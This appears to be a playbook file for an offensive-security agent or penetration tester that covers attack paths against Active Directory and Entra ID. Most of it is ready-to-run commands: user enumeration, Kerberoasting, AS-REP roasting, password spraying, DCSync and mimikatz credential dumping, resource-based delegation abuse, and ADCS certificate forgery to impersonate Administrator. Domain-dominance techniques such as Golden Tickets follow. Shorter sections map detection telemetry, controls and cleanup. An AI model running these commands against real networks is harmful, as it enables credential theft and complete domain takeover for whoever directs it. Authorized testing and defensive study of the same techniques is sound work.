---
name: 18-active-directory
description: Active Directory and Entra ID attack paths — enumeration, Kerberos abuse, ACL and delegation attacks, ADCS exploitation, credential dumping, and domain dominance, with defensive mapping.
domain: offensive-security
keywords: [active directory, kerberos, bloodhound, adcs, dcsync, kerberoast, asreproast, delegation, entra id]
mitre: [T1087.002, T1558, T1003.006, T1484, T1098]
---

# Active Directory

AD compromise is graph traversal. Build the graph, find the shortest path to
Domain Admin (or equivalent), and exploit the weakest edge.

## 1. Enumeration

```bash
# Unauthenticated
kerbrute userenum --dc dc01.corp.local -d corp.local users.txt
nmap -p 88,389,445,3389,5985 -sV dc01.corp.local

# Authenticated
bloodhound-python -u user -p 'pass' -d corp.local -ns 10.0.0.10 -c All
netexec ldap dc01.corp.local -u user -p 'pass' --users --groups
```

Collect: users, computers, groups, GPOs, OUs, trusts, sessions, ACLs, and
certificate templates. BloodHound CE is the default; Cypher queries beat
manual browsing.

## 2. Credential attacks

| Technique | Command | Notes |
|---|---|---|
| Kerberoasting | `impacket-GetUserSPNs corp.local/user:pass -dc-ip 10.0.0.10 -request` | Crack offline; RC4 is fastest |
| AS-REP roasting | `impacket-GetNPUsers corp.local/ -usersfile users.txt -no-pass` | Accounts without pre-auth |
| Password spraying | `netexec smb 10.0.0.0/24 -u users.txt -p 'Spring2026!' --continue-on-success` | Check lockout policy first |
| DCSync | `impacket-secretsdump corp.local/user:pass@dc01 -just-dc` | Requires replication rights |
| LSASS | `mimikatz sekurlsa::logonpasswords` | Noisy; prefer offline dumps |

## 3. ACL and delegation abuse

High-value edges:

- `GenericAll` / `GenericWrite` → reset password or set SPN.
- `WriteDACL` → grant yourself DCSync.
- `WriteOwner` → take ownership, then abuse.
- `AllowedToAct` (RBCD) → create a computer account, configure delegation.
- Unconstrained delegation → coerce a DC to authenticate, capture TGT.
- Constrained delegation → request a service ticket for the allowed SPN.

```bash
# RBCD
impacket-addcomputer corp.local/user:pass -computer-name 'EVIL$' -computer-pass 'Passw0rd!' -dc-ip 10.0.0.10
impacket-rbcd corp.local/user:pass -dc-ip 10.0.0.10 -delegate-from 'EVIL$' -delegate-to 'DC01$' -action write
impacket-getST corp.local/'EVIL$':'Passw0rd!' -spn cifs/dc01.corp.local -impersonate Administrator
```

## 4. ADCS

```bash
certipy find -u user@corp.local -p 'pass' -dc-ip 10.0.0.10 -vulnerable
certipy req -u user@corp.local -p 'pass' -ca CORP-CA -template VulnTemplate -upn administrator@corp.local
certipy auth -pfx administrator.pfx -dc-ip 10.0.0.10
```

Templates to hunt: `ESC1` (enrollee supplies subject), `ESC4` (writable template),
`ESC8` (HTTP enrollment relay), `ESC11` (relay to ICPR).

## 5. Domain dominance

- DCSync → krbtgt hash → Golden Ticket.
- `ntds.dit` extraction via volume shadow copy.
- Skeleton key / DSRM backdoor (only with explicit approval).
- Entra ID: consent phishing, app secrets, PIM role activation, token theft.

Report domain dominance as a single critical finding with the full path, plus
each edge as its own remediation item.

## 6. Detection and defense

| Attack | Telemetry | Control |
|---|---|---|
| Kerberoasting | 4769 with RC4 | Strong service account passwords, gMSA |
| AS-REP | 4768 pre-auth disabled | Enable pre-auth |
| DCSync | 4662 replication | Tier-0 isolation, monitor replication |
| ADCS | Certificate issuance | Remove enrollee-supplied subject |
| RBCD | 4741/4742 | Restrict computer creation |

## 7. Cleanup

Remove added computer accounts, revert ACL changes, delete certificates issued
during testing, and rotate every credential you touched.
